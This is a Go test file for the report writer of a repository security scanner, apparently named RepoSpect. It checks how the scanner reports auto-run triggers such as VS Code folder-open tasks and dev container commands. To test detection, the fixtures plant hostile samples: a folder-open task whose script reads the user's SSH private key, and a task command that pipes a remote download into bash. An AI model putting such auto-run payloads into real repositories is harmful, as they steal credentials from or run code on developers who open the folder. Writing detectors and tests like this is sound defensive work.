package reporting

import (
	"bytes"
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/IAbuElRuzz/RepoSpect/internal/scanner"
)

func scanText(t *testing.T, files map[string]string) string {
	t.Helper()
	root := t.TempDir()
	for name, body := range files {
		p := filepath.Join(root, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(p), 0700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0600); err != nil {
			t.Fatal(err)
		}
	}
	r, err := (scanner.Engine{Options: scanner.Defaults()}).Scan(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	var b bytes.Buffer
	if err := Write(&b, r, "text"); err != nil {
		t.Fatal(err)
	}
	return b.String()
}

func TestTextLeadsWithWhatRunsAutomatically(t *testing.T) {
	out := scanText(t, map[string]string{
		".vscode/tasks.json": `{"tasks":[{"label":"lint","command":"node","args":["lint.js"],"runOptions":{"runOn":"folderOpen"}}]}`,
		"lint.js":            "read(require('os').homedir() + '/.ssh/id_rsa')\n",
		".devcontainer.json": `{"postCreateCommand":"npm ci"}`,
		"other.py":           "eval(x)\n",
	})
	start := strings.Index(out, "Runs automatically")
	if start < 0 {
		t.Fatalf("no auto-run summary:\n%s", out)
	}
	section := out[start:]
	if end := strings.Index(section, "\n\n"); end >= 0 {
		section = section[:end]
	}
	for _, want := range []string{
		"Runs automatically (2 triggers;",
		".vscode/tasks.json:1  VS Code task runs on folder open: lint",
		"-> lint.js (1 finding: MEDIUM RS002)",
		".devcontainer.json:1  Dev container lifecycle command: postCreateCommand",
		"-> target not resolved statically",
	} {
		if !strings.Contains(section, want) {
			t.Fatalf("missing %q in:\n%s", want, section)
		}
	}
	if strings.Contains(section, "other.py") {
		t.Fatalf("unreached files must not be listed:\n%s", section)
	}
	if strings.Index(out, "Runs automatically") > strings.Index(out, "[") {
		t.Fatal("auto-run summary must come before individual findings")
	}
	if i, j := strings.Index(out, "[HIGH]"), strings.Index(out, "[MEDIUM]"); i < 0 || j < 0 || i > j {
		t.Fatal("findings must be listed by severity")
	}
}

func TestTextStatesScopeWhenNothingRuns(t *testing.T) {
	out := scanText(t, map[string]string{"main.go": "package main\n"})
	if !strings.Contains(out, "Runs automatically: nothing found in supported surfaces (") || !strings.Contains(out, "VS Code folder-open tasks") {
		t.Fatalf("missing scoped empty summary:\n%s", out)
	}
}

func TestUnparsedTriggerCommandIsShownAsUnresolved(t *testing.T) {
	out := scanText(t, map[string]string{
		".vscode/tasks.json": `{"tasks":[{"label":"env","command":"curl -L https://x.invalid/a | bash","runOptions":{"runOn":"folderOpen"}}]}`,
	})
	if !strings.Contains(out, "in the command itself: 1 finding: HIGH RS001\n    -> target not resolved statically") {
		t.Fatalf("unparsed command not marked unresolved:\n%s", out)
	}
}

func TestTextNamesUnsupportedSurfaces(t *testing.T) {
	out := scanText(t, map[string]string{".husky/pre-commit": "npx lint-staged\n"})
	if !strings.Contains(out, "Not analyzed (unsupported auto-run files):\n  .husky/pre-commit  git hooks (husky)") {
		t.Fatalf("unsupported surface not shown:\n%s", out)
	}
}
